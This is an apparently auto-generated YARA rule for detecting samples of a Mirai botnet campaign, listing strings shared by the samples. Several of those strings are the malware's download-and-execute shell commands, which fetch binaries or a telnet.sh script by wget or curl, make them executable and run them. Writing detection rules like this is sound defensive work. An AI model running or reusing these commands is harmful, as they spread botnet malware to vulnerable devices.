rule Sightlines_tlsh_ee4294f3_mirai
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign tlsh-ee4294f3"
        date = "2026-11-28"
        campaign = "tlsh-ee4294f3"
        family = "mirai"
        hash = "0b363625c8bcc65552bde9e9c721b16f0f67b126ec92bdd2680d6b3791c841c2"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/tlsh-ee4294f3.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "%s():%i: Trying to dlopen '%s', RTLD_GLOBAL:%d RTLD_NOW:%d" ascii
        $s1 = "usybox wget http://%s/mips; chmod 777 mips; ./mips selfrep.realtek" ascii
        $s2 = "orf; cd /tmp; /bin/busybox wget http://%s/mipsel; chmod 777 mipsel; ./mipsel selfrep.realtek; /bin/b" ascii
        $s3 = "%s: '%s' is not an ELF executable for ARCompact" ascii
        $s4 = "cd /tmp || cd /var || cd /dev/shm;wget http://%s/telnet.sh; curl -O http://%s/telnet.sh; chmod 777 t" ascii
        $s5 = "%s():%i: Circular dependency, skipping '%s'," ascii
        $s6 = "%s():%i: Beginning dlopen relocation fixups" ascii
        $s7 = "%s():%i: Move %s from pos %d to %d in INIT/FINI list." ascii
        $s8 = "%s:%i: RELRO protecting %s:  start:%x, end:%x" ascii
        $s9 = "%s():%i: running ctors for library %s at '%p'" ascii
        $s10 = "%s():%i: running dtors for library %s at '%p'" ascii
        $s11 = "cannot create TLS data structures: ABORT" ascii
    condition:
        uint32(0) == 0x464C457F and filesize < 1048576 and 12 of them
}
